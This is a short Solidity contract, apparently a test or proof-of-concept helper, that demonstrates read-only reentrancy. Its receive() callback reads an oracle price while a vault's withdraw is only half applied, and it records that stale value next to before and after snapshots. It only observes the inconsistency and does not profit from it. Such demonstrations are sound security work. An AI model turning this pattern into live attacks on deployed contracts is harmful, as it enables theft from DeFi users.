// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IVault} from "../interfaces/IVault.sol";
import {Oracle} from "../Oracle.sol";

/// @title Read-only reentrancy attacker.
/// @notice During the `withdraw` payout it reads `Oracle.price()` while the
///         vault is half-updated (balance already sent, totalDeposited not
///         yet decremented) and records the dirty value.
contract ReadOnlyAttacker {
    IVault public immutable vault;
    Oracle public immutable oracle;

    uint256 public priceBefore;
    uint256 public dirtyPrice;
    uint256 public priceAfter;

    constructor(IVault _vault, Oracle _oracle) {
        vault = _vault;
        oracle = _oracle;
    }

    function deposit(uint256 amount) external {
        vault.deposit{value: amount}();
    }

    function snapshot() external {
        priceBefore = oracle.price();
    }

    function withdraw(uint256 amount) external {
        vault.withdraw(amount);
    }

    function snapshotAfter() external {
        priceAfter = oracle.price();
    }

    receive() external payable {
        dirtyPrice = oracle.price();
    }
}
